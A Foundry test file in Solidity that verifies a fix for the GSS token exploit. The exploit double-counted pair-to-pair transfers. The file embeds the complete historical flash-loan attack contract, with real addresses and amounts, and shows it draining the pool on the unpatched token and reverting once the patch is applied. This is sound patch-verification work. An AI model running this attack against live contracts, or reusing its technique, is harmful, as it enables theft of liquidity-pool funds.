// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the GSS (Aug 2023) exploit.
//
// The bug: GSS._transfer runs processPair0() when a transfer touches the GSS/USDT pair and,
// in a separate `if`, processPair1() when it touches the GSS/GSSDAO pair. Each of them moves
// `amount` itself, so a transfer FROM one pair TO the other (pair0.skim(pair1)) is executed
// twice: the sending pair is debited twice and the receiving pair credited twice.
//
// The fix (patch/fix.diff): the second branch becomes `else if`, so a pair-to-pair transfer
// is processed (and moved) exactly once. The patched runtime in patch/runtime/<address>.hex is
// the patched source compiled with the on-chain contract's exact compiler settings, immutables
// carried over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-08-GSS_exp --match-path test/GSS_patch.sol -vv

address constant T_USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant T_GSS = 0x37e42B961AE37883BAc2fC29207A5F88eFa5db66;
address constant T_GSS_USDT_POOL = 0x1ad2cB3C2606E6D5e45c339d10f81600bdbf75C0;
address constant T_GSS_GSSDAO_POOL = 0xB4F4cD1cc2DfF1A14c4Aaa9E9434A92082855C64;
address constant T_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant T_DODO_POOL = 0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A;

/// The DeFiHackLabs attack from test/GSS_exp.sol, moved into its own contract so it can run
/// against both versions. Same flash loan, same calls, same constants.
contract GSSAttacker {
    function run() external {
        IDPPOracle(T_DODO_POOL).flashLoan(0, 30_000 ether, address(this), new bytes(1));
        IERC20(T_USDT).transfer(msg.sender, IERC20(T_USDT).balanceOf(address(this)));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        swap(T_USDT, T_GSS, 30_000 ether);
        IERC20(T_GSS).transfer(T_GSS_USDT_POOL, 707_162_351_662_098_288_993_328);

        IPancakePair(T_GSS_USDT_POOL).skim(T_GSS_GSSDAO_POOL);
        IPancakePair(T_GSS_USDT_POOL).sync();
        IPancakePair(T_GSS_GSSDAO_POOL).skim(address(this));

        swap(T_GSS, T_USDT, IERC20(T_GSS).balanceOf(address(this)));

        // pay back
        IERC20(T_USDT).transfer(msg.sender, 30_000 ether);
    }

    function swap(address tokenIn, address tokenOut, uint256 amountIn) internal {
        IERC20(tokenIn).approve(T_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        IUniswapV2Router(payable(T_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amountIn, 0, path, address(this), block.timestamp + 1000
        );
    }
}

contract GSSPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x37e42b961ae37883bac2fc29207a5f88efa5db66.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 31_108_559 - 1);
        vm.label(T_USDT, "USDT");
        vm.label(T_GSS, "GSS");
        vm.label(T_GSS_USDT_POOL, "GSS_USDT_POOL");
        vm.label(T_GSS_GSSDAO_POOL, "GSS_GSSDAO_POOL");
        vm.label(T_ROUTER, "PANCAKE_ROUTER_V2");
        vm.label(T_DODO_POOL, "DODOPool");
    }

    function _applyPatch() internal {
        vm.etch(T_GSS, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (GSSAttacker) {
        return new GSSAttacker{salt: bytes32(uint256(0x6553))}();
    }

    /// Control: the unpatched token lets the attacker drain the GSS/USDT pair.
    function test_vulnerable_exploitDrainsUsdtPool() public {
        uint256 poolUsdtBefore = IERC20(T_USDT).balanceOf(T_GSS_USDT_POOL);
        uint256 usdtBefore = IERC20(T_USDT).balanceOf(address(this));
        GSSAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = IERC20(T_USDT).balanceOf(address(this)) - usdtBefore;
        uint256 poolUsdtAfter = IERC20(T_USDT).balanceOf(T_GSS_USDT_POOL);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: GSS/USDT pool USDT before", poolUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: GSS/USDT pool USDT after", poolUsdtAfter, 18);
        assertGt(profit, 24_000 ether, "vulnerable GSS should pay the attacker > 24k USDT");
        assertLt(poolUsdtAfter, poolUsdtBefore - 24_000 ether, "pool loses its USDT");
    }

    /// The patched token: the pair-to-pair skim moves the surplus once, the attacker cannot
    /// repay the flash loan and the whole transaction reverts; the pool keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolUsdtBefore = IERC20(T_USDT).balanceOf(T_GSS_USDT_POOL);
        uint256 poolGssBefore = IERC20(T_GSS).balanceOf(T_GSS_USDT_POOL);
        (uint112 r0Before, uint112 r1Before,) = IPancakePair(T_GSS_USDT_POOL).getReserves();
        uint256 usdtBefore = IERC20(T_USDT).balanceOf(address(this));
        GSSAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPancakePair(T_GSS_USDT_POOL).getReserves();
        emit log_named_decimal_uint("patched: GSS/USDT pool USDT after", IERC20(T_USDT).balanceOf(T_GSS_USDT_POOL), 18);
        assertEq(IERC20(T_USDT).balanceOf(address(this)), usdtBefore, "attacker gains nothing");
        assertEq(IERC20(T_USDT).balanceOf(T_GSS_USDT_POOL), poolUsdtBefore, "pool keeps its USDT");
        assertEq(IERC20(T_GSS).balanceOf(T_GSS_USDT_POOL), poolGssBefore, "pool keeps its GSS");
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");
    }

    /// The patched token debits a pair-to-pair transfer once. Same first steps as the attack
    /// (buy, donate to pair0, skim pair0 -> pair1), stopped after the skim: pair0 loses exactly
    /// the surplus it held, and pair1 receives that surplus minus GSS's 5% pair0 fee.
    function test_patched_pairToPairTransferMovesAmountOnce() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(T_USDT, user, 30_000 ether);

        vm.startPrank(user);
        IERC20(T_USDT).approve(T_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = T_USDT;
        path[1] = T_GSS;
        IUniswapV2Router(payable(T_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            30_000 ether, 0, path, user, block.timestamp
        );
        IERC20(T_GSS).transfer(T_GSS_USDT_POOL, 707_162_351_662_098_288_993_328);
        vm.stopPrank();

        (uint112 r0,,) = IPancakePair(T_GSS_USDT_POOL).getReserves();
        uint256 pair0Bal = IERC20(T_GSS).balanceOf(T_GSS_USDT_POOL);
        uint256 surplus = pair0Bal - r0;
        uint256 pair1Before = IERC20(T_GSS).balanceOf(T_GSS_GSSDAO_POOL);

        IPancakePair(T_GSS_USDT_POOL).skim(T_GSS_GSSDAO_POOL);

        uint256 pair1Gain = IERC20(T_GSS).balanceOf(T_GSS_GSSDAO_POOL) - pair1Before;
        emit log_named_decimal_uint("patched: pair0 surplus skimmed", surplus, 18);
        emit log_named_decimal_uint("patched: pair0 GSS after skim", IERC20(T_GSS).balanceOf(T_GSS_USDT_POOL), 18);
        emit log_named_decimal_uint("patched: pair1 GSS gained", pair1Gain, 18);
        assertEq(IERC20(T_GSS).balanceOf(T_GSS_USDT_POOL), r0, "pair0 debited exactly once: balance == reserve0");
        // GSS takes the 3% / 1% / 1% pair0 fees separately, each rounded down.
        uint256 fees = surplus * 3 / 100 + surplus * 1 / 100 + surplus * 1 / 100;
        assertEq(pair1Gain, surplus - fees, "pair1 credited once, net of the 5% fee");
    }

    /// Honest trading still works on the patched token: buy GSS with USDT, then sell it back.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address user = makeAddr("trader");
        deal(T_USDT, user, 1_000 ether);

        vm.startPrank(user);
        IERC20(T_USDT).approve(T_ROUTER, type(uint256).max);
        IERC20(T_GSS).approve(T_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = T_USDT;
        path[1] = T_GSS;
        IUniswapV2Router(payable(T_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1_000 ether, 0, path, user, block.timestamp
        );
        uint256 gssBought = IERC20(T_GSS).balanceOf(user);
        assertGt(gssBought, 0, "bought GSS");

        path[0] = T_GSS;
        path[1] = T_USDT;
        IUniswapV2Router(payable(T_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            gssBought, 0, path, user, block.timestamp
        );
        vm.stopPrank();

        uint256 usdtBack = IERC20(T_USDT).balanceOf(user);
        emit log_named_decimal_uint("patched: GSS bought for 1000 USDT", gssBought, 18);
        emit log_named_decimal_uint("patched: USDT back after selling it", usdtBack, 18);
        assertEq(IERC20(T_GSS).balanceOf(user), 0, "all GSS sold");
        assertGt(usdtBack, 800 ether, "round trip only loses fees and price impact");
        assertLt(usdtBack, 1_000 ether, "no free USDT");
    }
}
